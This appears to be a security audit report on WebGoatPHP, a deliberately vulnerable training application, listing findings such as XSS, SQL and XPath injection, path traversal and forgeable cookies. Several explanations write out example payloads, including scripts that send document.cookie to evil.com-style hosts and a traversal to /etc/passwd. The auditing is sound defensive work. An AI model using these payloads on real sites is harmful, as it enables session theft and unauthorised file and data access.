
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS in user-supplied input rendered into lesson HTML
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: `$_POST['user']` (and `$_POST['resource']`, assigned to `$resource` at line 69) are attacker-controlled and interpolated directly into an HTML string that is appended to `$this->htmlContent` (line 87) without any HTML-escaping (e.g. `htmlspecialchars`). An attacker can submit a POST with `user=<script>document.location='http://evil.com/?c='+document.cookie</script>` (or a matching value for `resource`) and the injected JavaScript executes in the browser of anyone viewing the resulting page, enabling cookie theft/session hijacking, defacement, or CSRF against the victim. The `$userId` lookup fails safely (returns -1) for non-existent users but does not prevent the payload from being rendered, since the string is built regardless of the lookup result.

## challenges/single/BusinessLayerAccessControl/index.php

### [CRITICAL] Missing server-side authorization on Delete action (business layer access control bypass)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-862
- **Evidence**:
```php
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The only place "Delete" is rendered is for `admin` users (line 191-197), but the server-side handler performs **no authorization check whatsoever**: it never verifies that a session exists, and never verifies that `$loggedInUserRole == "admin"` before calling `deleteUser()`. Worse, it only computes the role *after* the check and then performs the delete unconditionally (the role check merely sets a lesson flag). Even an unauthenticated attacker (or any logged-in employee/manager) can send `POST action=Delete&user=N` and delete arbitrary users — including the admin account (`user=7`), a destructive, hard-to-reverse integrity attack. The client-side hiding of the button is the only "control", which is the classic business-layer access control flaw.

### [HIGH] IDOR: any (even unauthenticated) request can view any user's PII, salary and credit card data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89` (and `202-243`)
- **CWE**: CWE-639
- **Evidence**:
```php
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
```php
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
    ...
    <td>$userDetails[salary]</td>
    ...
    <td>$userDetails[cc_no]</td>
```
- **Explanation**: `showScreen3()` blindly trusts the attacker-supplied `$_POST['user']` identifier and never verifies that the requested ID belongs to the current session user or that the caller has a privileged role. The UI restricts which user an `employee` can select (line 168-170), but the server does not. Any user (the "View" handler is reached even without a valid session, since the branch does not consult `self::SESSION_NAME`) can POST `action=View&user=7` and retrieve the full record of any employee/manager/admin: street address, phone, salary, credit card number, and card limit — a direct horizontal/vertical privilege escalation and sensitive-data exposure.

### [MEDIUM] Passwords stored and compared in plaintext, with credentials hardcoded in source
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265` (seeding: `299-322`)
- **CWE**: CWE-261
- **Evidence**:
```php
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
return (count($userResult) > 0 ? 1: 0);
```
```php
('admin', 'John', 'Wayne', 'john', '129 Third St',
'New York, NY', '610-213-1134', '200000', '4437334565679921', '30000')"
```
- **Explanation**: Login performs a direct plaintext equality match against the `password` column, and `reset()` seeds the table with plaintext passwords (`larry`, `curly`, ..., `john`) committed in source control. Anyone with read access to the database or the source can recover every user's password and log in as the admin, defeating the only authentication boundary this lesson has. No hashing (e.g., `password_hash()`) is used anywhere.

### [MEDIUM] Cleartext storage of full credit card numbers
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:302` (data seeded at `308-321`)
- **CWE**: CWE-312
- **Evidence**:
```php
salary int, cc_no varchar(20),
cc_limit varchar(10))"
```
```php
'55000', '2578546969853547', '5000'),
```
- **Explanation**: Complete 16-digit primary account numbers are stored unencrypted in the lesson table and returned verbatim by `showScreen3()`. Combined with the IDOR above (View action has no authorization check), any request for an arbitrary user ID leaks a full usable PAN in cleartext, in violation of PCI DSS 3.4-style storage requirements. Card numbers should never be stored unmasked without encryption/tokenization.

## challenges/single/FailOpenAuthentication/index.php

### [CRITICAL] Fail-open authentication bypass via exception handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:78-91`
- **CWE**: CWE-288 (Authentication Bypass Using an Alternate Path) / CWE-754 (Improper Check for Unusual or Exceptional Conditions)
- **Evidence**:
```php
try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session value was already saved at line 76 (`$this->saveSessionData(self::SESSION_NAME, $_POST['username'])`) *before* credentials are validated. If credential validation throws an exception — e.g. by submitting the login form without the `password` parameter, causing an undefined-index error that the framework's error handler converts to an exception, or by supplying an array as `username`/`password` (`password[]=`) to trigger a type-comparison error — the `catch` block runs *without* deleting the session. Line 99 then treats the user as logged in because `getSessionData()` returns the attacker-controlled username. An attacker bypasses authentication entirely by simply omitting or malformed-ing one authentication parameter, gaining access as any username including `webgoat`. The exception handler fails "open" instead of denying access.

### [HIGH] Reflected/stored XSS via unescaped session username
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```php
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` originates directly from `$_POST['username']` (line 76) and is stored in the session without sanitization, then concatenated verbatim into the HTML response in `showWelcomeMessage()`. An attacker submits `username=<script>alert(document.cookie)</script>` (or `<img src=x onerror=...>`); on the failing-open path above the session is kept, so the payload executes on the welcome page for that session. Since the value persists in session storage, the XSS is stored and re-fires on every authenticated page view, enabling session-token theft or actions under the victim's session.

### [MEDIUM] Hardcoded plaintext credentials in source code
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```php
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are committed to the source repository in plaintext. Anyone with read access to the codebase (including public repositories or source disclosure via VCS/domain misconfiguration) can authenticate with `webgoat`/`webgoat` without any guessing. Credentials should be stored hashed and loaded from a secrets store or configuration excluded from version control.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Missing authorization check on configuration page (Forced Browsing)
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-862
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: Access to the "configuration page" is granted purely based on the requested URL path (`__r` ends with `/conf`) with no verification of session state, user identity, or administrative privileges. Any unauthenticated attacker who guesses or navigates directly to the `/conf` route bypasses the intended access control and reaches the admin configuration page ("Welcome to the configuration page. You can reset the admin password"). In this lesson the exposed page is intentionally simulated and only renders content/marks the lesson complete, so the direct impact here is limited to the access-control bypass itself (information/feature exposure), but the pattern demonstrates how privileged pages reachable only by URL obscurity can be accessed by forced browsing — exactly the weakness this lesson is designed to illustrate.

## challenges/single/ForgotPassword/index.php

### [HIGH] Reflected XSS via unescaped `$_POST['username']` in HTML output
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The user-supplied `username` POST parameter is interpolated directly into HTML and rendered on the page without any output encoding (`htmlspecialchars`, etc.). Since the required "favorite color" (`green`) is a trivially guessable dictionary word, an attacker can satisfy the `if` condition on line 73 with `username` set to a payload such as `<script>document.location='//evil.com/?c='+document.cookie</script>`; when the form result page renders, the injected script executes in the victim's browser session (key point: this page is part of the WebGoatPHP application, so cookies/session tokens of the app context are exposed). This is a stored-in-effect/reflected XSS enabling session hijacking, credential theft, or defacement within the application origin.

### [MEDIUM] Hardcoded plaintext credentials in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: A real-looking password (`!sj@LHU88&2G`) for the `admin` account is hardcoded in source. Anyone with read access to the repository or the deployed source (e.g., via source disclosure, backup files, or version-control history) obtains valid credentials that may be reused against the actual application's authentication or other systems where the same password is reused. Secrets must never be embedded in code.

### [MEDIUM] No brute-force protection on credential-recovery endpoint
- **File**: `challenges/single/ForgotPassword/index.php:71-86`
- **CWE**: CWE-307
- **Evidence**:
```php
if (isset($_POST['submit'])) {

    if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
```
- **Explanation**: The "forgot password" answer check accepts unauthenticated guesses with no rate limiting, account lockout, CAPTCHA, or delay (the lesson hints even confirm "There is no lock out policy in place, brute force your way!"). Since the secret is a low-entropy value from a small candidate set (common colors), an attacker can trivially enumerate the answer and recover the password on any number of attempts, defeating the security question mechanism. The comparison `==` is also not constant-time, though that is secondary to the absence of throttling.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie set without the HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The `unique2u` cookie, which holds a session-identifier-looking value (`SESSION-123456678`), is emitted with the last `setcookie()` argument (the `$httponly` flag) explicitly set to `false`. Without the HttpOnly attribute the cookie is readable from client-side JavaScript via `document.cookie`, so any XSS vulnerability anywhere on the site (this lesson is even categorized under "Cross-Site Scripting (XSS)") allows an attacker to steal the session token and hijack the victim's session. The code path at line 76 shows the author knows how to set the flag to `true`, confirming line 60 is the insecure default state served to every user who loads the lesson.

## challenges/single/HiddenFields/index.php

### [HIGH] Client-controlled price field enables parameter tampering (price manipulation)
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-602 (Client-Side Enforcement of Server-Side Security) / CWE-20 (Improper Input Validation)
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The price used to compute the charged amount is taken directly from a user-controllable POST parameter (a hidden form field, per the lesson hints), rather than being looked up server-side from a trusted source (e.g., product catalog database). An attacker can intercept the request and tamper with the hidden `price` field to any value (e.g., `0` or `1`), causing the server to compute and accept a fraudulent charge total — a classic "hidden field tampering" business-logic flaw where financial decisions are based on client-supplied data. The value is also never validated (no whitelist of known product prices, no sanity check on `quantity`), so arbitrary amounts can be charged.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via unsanitized POST parameter
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The user-supplied `username` parameter is URL-decoded and then appended directly into the HTML page content without any output encoding (`htmlspecialchars`) on line 73. An attacker can submit a POST request with `username=<script>document.location='//evil.example/?c='+document.cookie</script>` (or use `<img src=x onerror=...>`); the decoded payload is rendered in the victim's browser when the form response is viewed, allowing cookie theft, session hijacking, or defacement of the lesson page. The `str_replace("\n", "<br>")` call only affects the "correct answer" branch and provides no security filtering whatsoever — arbitrary HTML/JavaScript passes through unchanged in both branches. Since this is a training platform likely deployed with authentication, a stored/reflected XSS here can compromise the sessions of other users who are tricked into submitting or viewing a crafted request.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated `$_POST['station']` in query
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The user-controlled `$_POST['station']` value (passed as `$id` from line 106) is concatenated directly into the SQL statement without parameterization, escaping, or type validation. An attacker can submit e.g. `101 OR 1 = 1` to return all rows, or use `UNION SELECT`/stacked statements to extract arbitrary data from other database tables (depending on the underlying driver's capabilities via `\jf::SQL`). Impact: full read access to the database reachable by the application, potentially exposing other users' or application data.

### [MEDIUM] Reflected XSS by echoing raw `$_POST['station']` into HTML
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw user-supplied `$_POST['station']` value is interpolated directly into the HTML output without `htmlspecialchars()` or any output encoding. An attacker can craft a link or auto-submitting form posting a `station` value such as `<script>document.location='https://evil.example/?c='+document.cookie</script>`, causing arbitrary JavaScript execution in the victim's browser in the context of the application. Impact: session hijacking, defacement, or driving authenticated actions on behalf of the victim.

### [LOW] Query results reflected into HTML without escaping
- **File**: `challenges/single/NumericSQLInjection/index.php:109-116`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "
<tr>
    <td>$result[station]</td>
    <td>$result[name]</td>
    <td>$result[state]</td>
    <td>$result[min_temp]</td>
    <td>$result[max_temp]</td>
</tr>";
```
- **Explanation**: Database values fetched via the injectable query (line 147) are echoed into the page without HTML encoding. Combined with the SQL injection above, an attacker can inject a stored/reflected payload (e.g., via `UNION SELECT ... '<img src=x onerror=alert(1)>' ...`) so that malicious markup originating from the database is rendered and executed in the browser. Impact: XSS chained with the SQL injection, enabling script execution in other users' sessions.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path traversal — arbitrary file read via unsanitized `$_POST['file']`
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    ...
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly onto the "allowed" directory path and passed to `file_get_contents()` with no normalization or allowlist check. An attacker can simply POST `file=../../../../etc/passwd` (or e.g. `../index.php`) and read any file on the filesystem readable by the web-server user, including application source code, configuration files with credentials, and system files. The trailing check for a `/` in the filename (line 95) is the lesson's "success" condition, confirming the traversal is reachable and unblocked.

### [MEDIUM] Reflected XSS via unescaped `$_POST['file']` echoed into HTML
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The raw, attacker-controlled `file` POST parameter is interpolated into the HTML response without `htmlspecialchars()` (or equivalent). A crafted POST such as `file=<img src=x onerror=alert(document.cookie)>` results in the payload being rendered and executed in the victim's browser. Since it is a POST, exploitation requires the attacker to lure a victim to an attacker-hosted auto-submitting form (or use CSRF), leading to session/cookie theft or in-app actions in the victim's context. The same parameter is later embedded in a `value`/pre context, so encoding must be context-appropriate, but line 91 is a direct sink.

### [LOW] Full server filesystem path disclosure
- **File**: `challenges/single/PathBasedAccessControl/index.php:66-67`
- **CWE**: CWE-200
- **Evidence**:
```php
$this->htmlContent .= "<h4>Current Directory : </h4>
                       <p>$allowedDir</p><br>";
```
- **Explanation**: The absolute server-side path (`__DIR__."/files/"`) is exposed directly in the rendered page. While not exploitable on its own, this information leak (information disclosure) helps an attacker craft precise path-traversal payloads and enumerate the deployment layout, compounding the traversal vulnerability above.

## challenges/single/SessionFixation/index.php

### [MEDIUM] Stored/reflected XSS via unsanitized session-stored user input
- **File**: `challenges/single/SessionFixation/index.php:79` (stored) and `:148` (output)
- **CWE**: CWE-79
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
...
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: The attacker-controlled `$_POST['content']` value is validated only with `strpos($_POST['content'], "?SID=")` (line 76), which merely requires the substring `?SID=` to appear somewhere in the input. Any payload such as `<script>...?SID=...</script>` or `<img src=x onerror=alert(1)?SID=1>` passes this check and is stored in the session. When the lesson reaches stage 2, `showStage2()` concatenates the stored content directly into `$this->htmlContent` with no HTML encoding, so the injected markup is rendered in the victim's browser. If this lesson framework's rendered content is shared across users (e.g., session data persisted server-side per lesson account), this becomes a stored XSS; even in a single-session context it allows arbitrary script execution in the page origin, enabling session token theft — which is especially ironic and impactful in a lesson whose whole purpose is session hijacking. The output should be HTML-encoded (e.g., `htmlspecialchars($emailContent, ENT_QUOTES)`) or rendered as plain text.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Forgeable authentication cookie using reversible, keyless encoding
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131-138`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```
    private function encode($string)
    {
        for ($i = 0; $i < strlen($string); $i++) {
            $string[$i] = chr(ord($string[$i]) + 1);
        }

        return strrev($string);
    }
```
- **Explanation**: The authentication cookie is not cryptographically protected — it is merely the username concatenated with a static salt, then character-shifted by +1 and reversed (`encode("alice12345")` → `"65432fejmb"`). This transformation is trivially reversible by anyone who observes a single cookie value, and the scheme is guessable without any observation since the salt is hardcoded (see related finding). An attacker who never logged in can simply craft the cookie for any of the known accounts, e.g. `AuthCookie=65432fejmb` for `alice`, and the check at lines 91-99 will treat them as fully authenticated, awarding an authenticated session and lesson completion without valid credentials. Session tokens must be high-entropy, server-side-validated values (e.g., cryptographically signed or random session IDs stored server-side), not obfuscated usernames.

### [HIGH] Hardcoded credentials and static secret salt in source code
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
    const USERNAME1 = "webgoat";
    const USERNAME2 = "owasp";
    const USERNAME3 = "alice";
    const SALT = "12345";
```
- **Explanation**: The valid usernames are embedded directly in the source, and authentication is accepted whenever `username == password` (lines 71, 74), so the credential pairs `webgoat:webgoat` and `owasp:owasp` are trivially known to anyone with source access (or via guessable "username as password" policy). Combined with the static salt `12345` used in cookie generation, any user of the application (or anyone who reads the code) can compute a valid `AuthCookie` for `alice` — the privileged third account whose password is not even needed on the login form — entirely offline. Hardcoded secrets and degenerate credential schemes allow complete bypass of authentication.

### [MEDIUM] Unsalted/weak verification and lesson-completion forgery via client-controlled input
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:95-98`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```
            } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
                // If the cookie is correctly guessed
                $this->showWelcomeMessage(self::USERNAME3);
                $this->setCompleted(true);
            }
```
- **Explanation**: The security decision ("user is authenticated as alice" and "lesson completed") rests entirely on a client-supplied cookie value that is validated with a loose `==` comparison against a deterministically derivable string. There is no server-side session state, no HMAC/signature, and no rate limiting on guessing, so an attacker can brute-force or derive the value and present it in a single request to authenticate as `alice` and mark the challenge complete. Any value reaching `setCompleted(true)` must be backed by a server-side verified session, not a guessable client-side token.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath injection via unsanitized POST parameters
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: Both `$_POST['username']` and `$_POST['pass']` are interpolated directly into the XPath query string without any escaping or use of parameterized queries (e.g., `XPathParameter`/`XSLTProcessor` with bound params). An attacker can submit `username = ' or '1'='1` (or `' or 'a'='a` / `‘ or 1=1 or ’`) to break out of the string literal and make the predicate always-true, causing `count($employees) > 1` and thereby bypassing the authentication check (`setCompleted(true)`) and retrieving data of arbitrary/all employee records (login IDs, account numbers, salaries), an authentication bypass and information disclosure. Since the injected payload is attacker-controlled XPath, more complex payloads (e.g., boolean-based enumeration of node values) can be used to extract the full contents of `employees.xml`.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS in PIN validation error message
- **File**: `challenges/single/XSS1/index.php:71-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` value is interpolated directly into an HTML response without any output encoding (`htmlspecialchars`, etc.). An attacker can submit a POST request with `pin=<script>...</script>` (which passes neither validation check, so it always lands in the error branch) and have arbitrary JavaScript execute in the victim's browser context. As the lesson hints themselves state, this can be used to steal the `JSESSIONID` cookie (session hijacking) or access sensitive form fields. Since it is a POST parameter, it is exploitable via a crafted auto-submitting form on an attacker-controlled page (there is no CSRF token on this form either), enabling a drive-by reflected XSS attack against authenticated users. Mitigation: encode `$pin` with `htmlspecialchars($pin, ENT_QUOTES, 'UTF-8')` before embedding it in HTML.

### [LOW] Missing CSRF protection on lesson state changes
- **File**: `challenges/single/XSS1/index.php:66-81`
- **CWE**: CWE-352
- **Evidence**:
```php
if (isset($_POST['submit'])) {

    $pin = $_POST['pin'];
    ...
}

// If the submission is correct
if (isset($_POST['success'])) {
    $this->setCompleted(true);
}
```
- **Explanation**: Neither the lesson submission nor the `success` state-change endpoint validates a CSRF token or the HTTP method. A cross-origin attacker can auto-submit a POST containing `success=1` to mutate the victim's lesson/application state (mark lessons completed or trigger other state changes) without the user's consent. Impact is limited because the affected state is confined to the training application, hence LOW severity.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
...
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: User-supplied input from `$_POST['message']` is stored in the database (`addMessage`, line 111) without any sanitization or validation, and is later rendered directly into the HTML response at line 78 with no output encoding (`htmlspecialchars`, etc.). An attacker can submit a payload such as `<script>document.location='http://evil.com/?c='+document.cookie</script>` as a message. The payload is persisted (stored XSS), so every user who loads the lesson page afterwards — including the victim whose completion requires viewing the page — has the attacker's JavaScript executed in the context of the application origin. This allows session/cookie theft, session hijacking, defacement, and arbitrary actions on behalf of any visiting user. Additionally, the payload persists in the database across requests until an admin explicitly deletes the messages, amplifying the impact to all subsequent visitors.

## challenges/single/XSS3/index.php

### [HIGH] Reflected/Stored Cross-Site Scripting via unsanitized POST input
- **File**: `challenges/single/XSS3/index.php:61-63`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The raw, user-controlled `$_POST['message']` value is passed directly to `addMessage()` with no output encoding, sanitization, or validation. Assuming `addMessage()` renders the message into the lesson's HTML output (as the lesson's own hints indicate — e.g., a `<script>` payload will execute), an attacker can inject arbitrary JavaScript by submitting a POST request with `submit=1` and `message=<script>...</script>` or an event-handler payload such as `<img src=x onerror=alert(document.cookie)>`. Any user (including an administrator) who views the page containing the injected message has the script executed in the context of the application origin, enabling session/cookie theft, credential harvesting, or actions performed on behalf of the victim. Note: this file is part of an intentionally vulnerable training challenge ("XSS 3 (DOM)"), so the flaw is by design — but as written, the code contains a genuine, exploitable XSS sink that must be neutralized (e.g., `htmlspecialchars($msg, ENT_QUOTES, 'UTF-8')` at render time) before the code is ever reused in a non-training context.
